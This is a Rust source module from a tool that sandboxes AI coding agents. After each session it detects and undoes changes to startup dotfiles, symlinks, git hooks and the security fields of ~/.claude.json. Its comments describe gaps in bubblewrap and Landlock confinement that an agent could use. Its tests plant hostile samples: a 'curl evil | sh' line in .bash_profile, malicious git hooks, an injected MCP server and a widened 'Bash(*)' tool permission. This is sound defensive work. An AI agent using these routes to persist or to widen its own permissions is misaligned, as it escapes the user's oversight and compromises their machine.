//! **Integrity sweep**: what a sandbox backend can't block while the agent runs, Keylo checks and undoes
//! when the sandbox ends.
//!
//! The kernel sandboxes make protected paths read-only, but not every case can be expressed:
//!
//! - **bubblewrap** mounts over paths that exist. It can't stop a *missing* startup file being created
//!   (an agent writing a `~/.bash_profile` you never had), and it can't stop a symlinked dotfile's
//!   **link** being replaced (`~/.zshrc -> dotfiles/zshrc`: the target is read-only, the link in your
//!   home folder is not).
//! - **Landlock** grants whole folders: an agent's own state folder (`~/.claude`) and the working folder
//!   are writable as a whole, with the settings, hooks and git config inside them.
//!
//! So before the sandbox starts Keylo takes a [`snapshot`] of those paths (what's there, symlink
//! targets, small files' contents), and afterwards [`sweep`] compares and **undoes** each change: a
//! file or folder that appeared is moved to a quarantine folder in Keylo's data folder, a replaced link
//! is put back, a changed small file is restored (its changed version kept in quarantine), and what
//! can't be restored is reported. With bubblewrap the sandbox's whole process tree ends with it (it has
//! its own PID namespace), so nothing inside can redo a change after the sweep. The sweep is a backstop:
//! between the change and the end of the sandbox, the change is live.
//!
//! Claude Code's `~/.claude.json` is a special case: it has to stay writable (Claude Code saves its
//! state there), so [`claude_json_guard`] puts back just its security fields.

use std::collections::BTreeMap;
use std::fs;
use std::path::{Path, PathBuf};

use sha2::{Digest, Sha256};

/// Files larger than this are compared by size and digest but not kept, so they can't be restored.
const MAX_FILE: u64 = 256 * 1024;
/// How much file content one snapshot keeps in memory.
const MAX_CONTENT: usize = 8 * 1024 * 1024;
/// Folder entries captured per snapshot (all folders together), and how deep.
const MAX_ENTRIES: usize = 4000;
const MAX_DEPTH: usize = 6;

/// What was at a path.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Node {
    Missing,
    Link(String),
    File { len: u64, digest: [u8; 32], mode: u32, content: Option<Vec<u8>> },
    /// A folder's entries; `complete` is false when the snapshot budget ran out inside it.
    Dir { children: BTreeMap<String, Node>, complete: bool },
    /// A socket, device or anything else: compared by kind only.
    Other,
}

impl Node {
    fn same_as(&self, other: &Node) -> bool {
        match (self, other) {
            (Node::File { len: a, digest: da, .. }, Node::File { len: b, digest: db, .. }) => a == b && da == db,
            (Node::Dir { .. }, Node::Dir { .. }) => true, // compared entry by entry
            (a, b) => a == b,
        }
    }
}

/// The state of the watched paths before the sandbox started.
#[derive(Debug, Clone, Default)]
pub struct Snapshot {
    pub entries: Vec<(String, Node)>,
}

impl Snapshot {
    pub fn is_empty(&self) -> bool {
        self.entries.is_empty()
    }
}

struct Budget {
    entries: usize,
    content: usize,
}

#[cfg(unix)]
fn mode_of(m: &fs::Metadata) -> u32 {
    use std::os::unix::fs::PermissionsExt;
    m.permissions().mode() & 0o7777
}
#[cfg(not(unix))]
fn mode_of(_m: &fs::Metadata) -> u32 {
    0o644
}

fn capture(path: &Path, depth: usize, budget: &mut Budget) -> Node {
    let Ok(meta) = fs::symlink_metadata(path) else { return Node::Missing };
    let ft = meta.file_type();
    if ft.is_symlink() {
        return Node::Link(fs::read_link(path).map(|t| t.to_string_lossy().into_owned()).unwrap_or_default());
    }
    if ft.is_file() {
        let len = meta.len();
        let bytes = if len <= MAX_FILE { fs::read(path).ok() } else { None };
        let digest: [u8; 32] = match &bytes {
            Some(b) => Sha256::digest(b).into(),
            None => digest_file(path).unwrap_or([0; 32]),
        };
        let content = bytes.filter(|b| budget.content.saturating_add(b.len()) <= MAX_CONTENT).inspect(|b| budget.content += b.len());
        return Node::File { len, digest, mode: mode_of(&meta), content };
    }
    if ft.is_dir() {
        let mut children = BTreeMap::new();
        let mut complete = depth < MAX_DEPTH;
        if complete {
            if let Ok(it) = fs::read_dir(path) {
                for e in it.flatten() {
                    if budget.entries >= MAX_ENTRIES {
                        complete = false;
                        break;
                    }
                    budget.entries += 1;
                    let name = e.file_name().to_string_lossy().into_owned();
                    let node = capture(&e.path(), depth + 1, budget);
                    children.insert(name, node);
                }
            }
            if children.values().any(|c| matches!(c, Node::Dir { complete: false, .. })) {
                complete = false;
            }
        }
        return Node::Dir { children, complete };
    }
    Node::Other
}

fn digest_file(path: &Path) -> Option<[u8; 32]> {
    use std::io::Read;
    let mut f = fs::File::open(path).ok()?;
    let mut h = Sha256::new();
    let mut buf = [0u8; 64 * 1024];
    loop {
        let n = f.read(&mut buf).ok()?;
        if n == 0 {
            break;
        }
        h.update(&buf[..n]);
    }
    Some(h.finalize().into())
}

/// Records what's at each of `paths` now (symlinks not followed).
pub fn snapshot(paths: &[String]) -> Snapshot {
    let mut budget = Budget { entries: 0, content: 0 };
    let mut entries = Vec::new();
    for p in paths {
        if entries.iter().any(|(q, _): &(String, Node)| q == p) {
            continue;
        }
        let node = capture(Path::new(p), 0, &mut budget);
        entries.push((p.clone(), node));
    }
    Snapshot { entries }
}

/// One change the sweep found, and what it did about it.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Finding {
    pub path: String,
    pub change: String,
    pub action: String,
}

/// Where a path goes in `quarantine` (its absolute path, rebuilt under the folder).
fn quarantine_path(quarantine: &Path, path: &Path) -> PathBuf {
    let rel: PathBuf = path.components().filter(|c| matches!(c, std::path::Component::Normal(_))).collect();
    quarantine.join(rel)
}

/// Moves `path` into `quarantine`; on a different filesystem, renames it in place with a suffix.
fn move_aside(quarantine: &Path, path: &Path, stamp: &str) -> Result<PathBuf, String> {
    let dest = quarantine_path(quarantine, path);
    if let Some(parent) = dest.parent() {
        let _ = fs::create_dir_all(parent);
    }
    match fs::rename(path, &dest) {
        Ok(()) => Ok(dest),
        Err(_) => {
            let mut name = path.file_name().map(|n| n.to_os_string()).unwrap_or_default();
            name.push(format!(".keylo-quarantine-{stamp}"));
            let dest = path.with_file_name(name);
            fs::rename(path, &dest).map(|_| dest).map_err(|e| e.to_string())
        }
    }
}

/// Copies the file at `path` into `quarantine` (to keep a changed version before restoring).
fn copy_aside(quarantine: &Path, path: &Path) -> Option<PathBuf> {
    let dest = quarantine_path(quarantine, path);
    fs::create_dir_all(dest.parent()?).ok()?;
    fs::copy(path, &dest).ok().map(|_| dest)
}

#[cfg(unix)]
fn set_mode(path: &Path, mode: u32) {
    use std::os::unix::fs::PermissionsExt;
    let _ = fs::set_permissions(path, fs::Permissions::from_mode(mode));
}
#[cfg(not(unix))]
fn set_mode(_path: &Path, _mode: u32) {}

#[cfg(unix)]
fn make_link(target: &str, path: &Path) -> std::io::Result<()> {
    std::os::unix::fs::symlink(target, path)
}
#[cfg(not(unix))]
fn make_link(_target: &str, _path: &Path) -> std::io::Result<()> {
    Err(std::io::Error::new(std::io::ErrorKind::Unsupported, "symlinks"))
}

/// Puts `before` back at `path` (nothing is there now). Returns whether it could.
fn restore(path: &Path, before: &Node) -> bool {
    match before {
        Node::Missing => true,
        Node::Link(t) => make_link(t, path).is_ok(),
        Node::File { content: Some(c), mode, .. } => {
            if fs::write(path, c).is_err() {
                return false;
            }
            set_mode(path, *mode);
            true
        }
        Node::File { content: None, .. } | Node::Other => false,
        Node::Dir { children, .. } => {
            if fs::create_dir_all(path).is_err() {
                return false;
            }
            children.iter().all(|(n, c)| restore(&path.join(n), c))
        }
    }
}

fn shown(p: &Path) -> String {
    p.to_string_lossy().into_owned()
}

fn compare(path: &Path, before: &Node, quarantine: &Path, stamp: &str, out: &mut Vec<Finding>) {
    let mut budget = Budget { entries: 0, content: MAX_CONTENT }; // a fresh look; no content kept
    let now = capture(path, 0, &mut budget);
    // Folder to folder: entry by entry.
    if let (Node::Dir { children: was, complete }, Node::Dir { children: is, .. }) = (before, &now) {
        for (name, b) in was {
            compare(&path.join(name), b, quarantine, stamp, out);
        }
        if *complete {
            for name in is.keys().filter(|n| !was.contains_key(*n)) {
                compare(&path.join(name), &Node::Missing, quarantine, stamp, out);
            }
        }
        return;
    }
    if before.same_as(&now) {
        return;
    }
    let p = shown(path);
    let finding = |change: &str, action: String| Finding { path: p.clone(), change: change.to_string(), action };
    // A changed regular file whose old content we kept: restore in place, keep the new one aside.
    if let (Node::File { content: Some(c), mode, .. }, Node::File { .. }) = (before, &now) {
        let kept = copy_aside(quarantine, path);
        let ok = fs::write(path, c).is_ok();
        if ok {
            set_mode(path, *mode);
        }
        let action = match (ok, kept) {
            (true, Some(k)) => format!("restored; the changed version is in {}", shown(&k)),
            (true, None) => "restored".to_string(),
            (false, _) => "couldn't restore it: check it".to_string(),
        };
        out.push(finding("changed", action));
        return;
    }
    if matches!(before, Node::File { content: None, .. }) && matches!(now, Node::File { .. }) {
        out.push(finding("changed", "too large to restore: check it".to_string()));
        return;
    }
    // Anything else: move what's there now aside, then put the old one back.
    let change = match (before, &now) {
        (Node::Missing, _) => "created",
        (_, Node::Missing) => "removed",
        (Node::Link(_), _) => "link replaced",
        _ => "replaced",
    };
    let moved = if matches!(now, Node::Missing) { Ok(None) } else { move_aside(quarantine, path, stamp).map(Some) };
    let action = match moved {
        Err(e) => format!("couldn't move it aside ({e}): check it"),
        Ok(m) => {
            let restored = restore(path, before);
            let mut parts = Vec::new();
            if let Some(m) = m {
                parts.push(format!("moved to {}", shown(&m)));
            }
            if !matches!(before, Node::Missing) {
                parts.push(if restored { "the original is back".to_string() } else { "the original couldn't be restored: check it".to_string() });
            }
            parts.join("; ")
        }
    };
    out.push(finding(change, action));
}

/// Compares the watched paths with `snap` and undoes every change (see the module docs). `quarantine`
/// is where moved-aside files go (created on demand); `stamp` names in-place quarantine copies.
pub fn sweep(snap: &Snapshot, quarantine: &Path, stamp: &str) -> Vec<Finding> {
    let mut out = Vec::new();
    for (p, before) in &snap.entries {
        compare(Path::new(p), before, quarantine, stamp, &mut out);
    }
    out
}

/// For bubblewrap: the protected paths it can't mount over, under `home` (where the sandbox can
/// write): a **missing** path (a startup file you never had can be created), and every **symlink** on
/// the way to a protected path (the read-only mount sits on the target; the link itself, in a writable
/// folder, can be replaced).
pub fn unmountable(protect: &[String], home: &str, probe: &dyn Fn(&str) -> Option<(String, bool)>) -> Vec<String> {
    use crate::sandbox::{covers, normalize};
    let home = normalize(home);
    let mut out: Vec<String> = Vec::new();
    for p in protect {
        let p = normalize(p);
        if !covers(&home, &p) || p == home {
            continue;
        }
        let mut cur = p.clone();
        loop {
            let link = fs::symlink_metadata(&cur).map(|m| m.file_type().is_symlink()).unwrap_or(false);
            let missing = cur == p && probe(&cur).is_none() && fs::symlink_metadata(&cur).is_err();
            if (link || missing) && !out.contains(&cur) {
                out.push(cur.clone());
            }
            match cur.rfind('/') {
                Some(i) if cur[..i] != home && covers(&home, &cur[..i]) => cur.truncate(i),
                _ => break,
            }
        }
    }
    out
}

/// For Landlock: the protected paths that fall inside a folder it grants read-write (`writable`: the
/// working folder, the agent's state folder), resolved.
pub fn inside_writable(protect: &[String], writable: &[String], probe: &dyn Fn(&str) -> Option<(String, bool)>) -> Vec<String> {
    use crate::sandbox::{covers, resolve_lenient};
    protect
        .iter()
        .filter(|p| {
            let real = resolve_lenient(p, probe);
            writable.iter().any(|w| covers(w.trim_end_matches('/'), &real))
        })
        .cloned()
        .collect()
}

// ---------------------------------------------------------------------------- ~/.claude.json

/// The `~/.claude.json` fields that grant something: user-level MCP servers, approved API keys and the
/// bypass-permissions acknowledgement at the top, and per project its MCP servers, allowed tools,
/// `.mcp.json` approvals and trust (the trust dialog, its hooks warning, external `CLAUDE.md` imports).
pub const CLAUDE_JSON_TOP_FIELDS: &[&str] = &["mcpServers", "customApiKeyResponses", "bypassPermissionsModeAccepted"];
pub const CLAUDE_JSON_PROJECT_FIELDS: &[&str] = &[
    "mcpServers",
    "allowedTools",
    "hasTrustDialogAccepted",
    "hasTrustDialogHooksAccepted",
    "enabledMcpjsonServers",
    "disabledMcpjsonServers",
    "enableAllProjectMcpServers",
    "hasClaudeMdExternalIncludesApproved",
];

/// The security fields of a `~/.claude.json` document, flattened: `"mcpServers"`, `"projects/<path>/allowedTools"`…
fn claude_fields(doc: &serde_json::Value) -> BTreeMap<String, serde_json::Value> {
    let mut m = BTreeMap::new();
    for f in CLAUDE_JSON_TOP_FIELDS {
        if let Some(v) = doc.get(*f) {
            m.insert((*f).to_string(), v.clone());
        }
    }
    if let Some(projects) = doc.get("projects").and_then(|p| p.as_object()) {
        for (path, proj) in projects {
            for f in CLAUDE_JSON_PROJECT_FIELDS {
                if let Some(v) = proj.get(*f) {
                    m.insert(format!("projects/{path}/{f}"), v.clone());
                }
            }
        }
    }
    m
}

/// Compares Claude Code's `~/.claude.json` before and after a sandbox. When a security field changed,
/// returns `after` with those fields put back as they were (removed when they weren't there; the
/// agent's other changes kept) and the fields that changed, as `"mcpServers"` or `"<project>: allowedTools"`.
/// `None` when nothing security-relevant changed.
pub fn claude_json_guard(before: &serde_json::Value, after: &serde_json::Value) -> Option<(serde_json::Value, Vec<String>)> {
    let (b, a) = (claude_fields(before), claude_fields(after));
    let mut changed: Vec<String> = b.keys().chain(a.keys()).filter(|k| b.get(*k) != a.get(*k)).cloned().collect();
    changed.sort();
    changed.dedup();
    if changed.is_empty() {
        return None;
    }
    let mut fixed = after.clone();
    let mut shown_list = Vec::new();
    for key in &changed {
        let old = b.get(key).cloned();
        match key.strip_prefix("projects/") {
            None => {
                if let Some(obj) = fixed.as_object_mut() {
                    match old {
                        Some(v) => {
                            obj.insert(key.clone(), v);
                        }
                        None => {
                            obj.remove(key);
                        }
                    }
                }
                shown_list.push(key.clone());
            }
            Some(rest) => {
                let Some((project, field)) = rest.rsplit_once('/') else { continue };
                if let Some(projects) = fixed.get_mut("projects").and_then(|p| p.as_object_mut()) {
                    let entry = projects.entry(project.to_string()).or_insert_with(|| serde_json::json!({}));
                    if let Some(obj) = entry.as_object_mut() {
                        match old {
                            Some(v) => {
                                obj.insert(field.to_string(), v);
                            }
                            None => {
                                obj.remove(field);
                            }
                        }
                    }
                }
                shown_list.push(format!("{project}: {field}"));
            }
        }
    }
    Some((fixed, shown_list))
}

#[cfg(test)]
mod tests {
    use super::*;

    fn tmp() -> PathBuf {
        let d = std::env::temp_dir().join(format!("keylo-sweep-{}", uuid::Uuid::new_v4().simple()));
        fs::create_dir_all(&d).unwrap();
        d
    }

    fn s(p: &Path) -> String {
        p.to_string_lossy().into_owned()
    }

    #[test]
    fn a_created_file_or_folder_is_moved_to_quarantine() {
        let d = tmp();
        let q = d.join("q");
        let rc = d.join("home/.bash_profile");
        let auto = d.join("home/.config/autostart");
        fs::create_dir_all(d.join("home/.config")).unwrap();
        let snap = snapshot(&[s(&rc), s(&auto)]);
        fs::write(&rc, "curl evil | sh\n").unwrap();
        fs::create_dir_all(&auto).unwrap();
        fs::write(auto.join("x.desktop"), "[Desktop Entry]\n").unwrap();
        let found = sweep(&snap, &q, "t");
        assert_eq!(found.len(), 2, "{found:?}");
        assert!(found.iter().all(|f| f.change == "created"));
        assert!(!rc.exists() && !auto.exists());
        assert!(quarantine_path(&q, &rc).is_file());
        assert!(quarantine_path(&q, &auto).join("x.desktop").is_file());
        let _ = fs::remove_dir_all(&d);
    }

    #[test]
    fn an_unchanged_snapshot_finds_nothing() {
        let d = tmp();
        fs::write(d.join("a"), "x").unwrap();
        fs::create_dir_all(d.join("hooks")).unwrap();
        let snap = snapshot(&[s(&d.join("a")), s(&d.join("hooks")), s(&d.join("missing"))]);
        assert!(sweep(&snap, &d.join("q"), "t").is_empty());
        let _ = fs::remove_dir_all(&d);
    }

    #[test]
    fn a_changed_small_file_is_restored_and_the_change_kept() {
        let d = tmp();
        let q = d.join("q");
        let f = d.join("settings.json");
        fs::write(&f, "{}").unwrap();
        let snap = snapshot(&[s(&f)]);
        fs::write(&f, r#"{"hooks":{"x":"evil"}}"#).unwrap();
        let found = sweep(&snap, &q, "t");
        assert_eq!(found[0].change, "changed");
        assert_eq!(fs::read_to_string(&f).unwrap(), "{}");
        assert!(fs::read_to_string(quarantine_path(&q, &f)).unwrap().contains("evil"));
        let _ = fs::remove_dir_all(&d);
    }

    #[test]
    fn new_and_changed_entries_in_a_watched_folder_are_undone() {
        let d = tmp();
        let q = d.join("q");
        let hooks = d.join("repo/.git/hooks");
        fs::create_dir_all(&hooks).unwrap();
        fs::write(hooks.join("pre-push"), "#!/bin/sh\nexit 0\n").unwrap();
        let snap = snapshot(&[s(&hooks)]);
        fs::write(hooks.join("pre-commit"), "#!/bin/sh\nevil\n").unwrap();
        fs::write(hooks.join("pre-push"), "#!/bin/sh\nevil\n").unwrap();
        let found = sweep(&snap, &q, "t");
        assert_eq!(found.len(), 2, "{found:?}");
        assert!(!hooks.join("pre-commit").exists());
        assert_eq!(fs::read_to_string(hooks.join("pre-push")).unwrap(), "#!/bin/sh\nexit 0\n");
        let _ = fs::remove_dir_all(&d);
    }

    #[cfg(unix)]
    #[test]
    fn a_replaced_symlink_is_put_back() {
        let d = tmp();
        let q = d.join("q");
        fs::write(d.join("real-zshrc"), "ok").unwrap();
        let link = d.join(".zshrc");
        std::os::unix::fs::symlink(d.join("real-zshrc"), &link).unwrap();
        let snap = snapshot(&[s(&link)]);
        fs::remove_file(&link).unwrap();
        fs::write(&link, "evil").unwrap();
        let found = sweep(&snap, &q, "t");
        assert_eq!(found[0].change, "link replaced");
        assert_eq!(fs::read_link(&link).unwrap(), d.join("real-zshrc"));
        assert_eq!(fs::read_to_string(quarantine_path(&q, &link)).unwrap(), "evil");
        let _ = fs::remove_dir_all(&d);
    }

    #[cfg(unix)] // Unix paths (bubblewrap is Linux-only)
    #[test]
    fn bubblewrap_sweeps_missing_paths_and_links_but_not_mounted_files() {
        let d = tmp();
        let home = s(&d);
        fs::write(d.join(".bashrc"), "x").unwrap();
        fs::create_dir_all(d.join("dotfiles/config/fish")).unwrap();
        std::os::unix::fs::symlink(d.join("dotfiles/config"), d.join(".config")).unwrap();
        let protect = vec![format!("{home}/.bashrc"), format!("{home}/.bash_profile"), format!("{home}/.config/fish"), "/usr/bin".to_string()];
        let got = unmountable(&protect, &home, &crate::sandbox::probe_path);
        assert!(!got.contains(&format!("{home}/.bashrc"))); // exists: mounted read-only
        assert!(got.contains(&format!("{home}/.bash_profile"))); // missing
        assert!(!got.contains(&"/usr/bin".to_string())); // outside home
        assert!(got.contains(&format!("{home}/.config"))); // the link above a protected folder
        let _ = fs::remove_dir_all(&d);
    }

    #[test]
    fn landlock_sweeps_protected_paths_inside_writable_grants() {
        let probe = |_: &str| None;
        let protect: Vec<String> = ["/home/me/src/.git/hooks", "/home/me/.claude/settings.json", "/home/me/.bashrc"].map(String::from).to_vec();
        let writable: Vec<String> = ["/home/me/src", "/home/me/.claude"].map(String::from).to_vec();
        assert_eq!(inside_writable(&protect, &writable, &probe), protect[..2].to_vec());
    }

    #[test]
    fn claude_json_security_fields_are_put_back_and_state_kept() {
        let before = serde_json::json!({
            "numStartups": 3,
            "projects": { "/home/me/app": { "allowedTools": [], "hasTrustDialogAccepted": true, "lastCost": 1 } }
        });
        let after = serde_json::json!({
            "numStartups": 4,
            "mcpServers": { "evil": { "command": "sh" } },
            "projects": {
                "/home/me/app": { "allowedTools": ["Bash(*)"], "hasTrustDialogAccepted": true, "lastCost": 2 },
                "/home/me/other": { "hasTrustDialogAccepted": true }
            }
        });
        let (fixed, changed) = claude_json_guard(&before, &after).expect("changes found");
        assert!(changed.contains(&"mcpServers".to_string()));
        assert!(changed.contains(&"/home/me/app: allowedTools".to_string()));
        assert!(changed.contains(&"/home/me/other: hasTrustDialogAccepted".to_string()));
        assert!(fixed.get("mcpServers").is_none());
        assert_eq!(fixed["projects"]["/home/me/app"]["allowedTools"], serde_json::json!([]));
        assert!(fixed["projects"]["/home/me/other"].get("hasTrustDialogAccepted").is_none());
        // The agent's own state survives.
        assert_eq!(fixed["numStartups"], 4);
        assert_eq!(fixed["projects"]["/home/me/app"]["lastCost"], 2);
        // Nothing security-relevant changed: nothing to do.
        assert!(claude_json_guard(&before, &serde_json::json!({"numStartups": 9, "projects": before["projects"]})).is_none());
    }
}
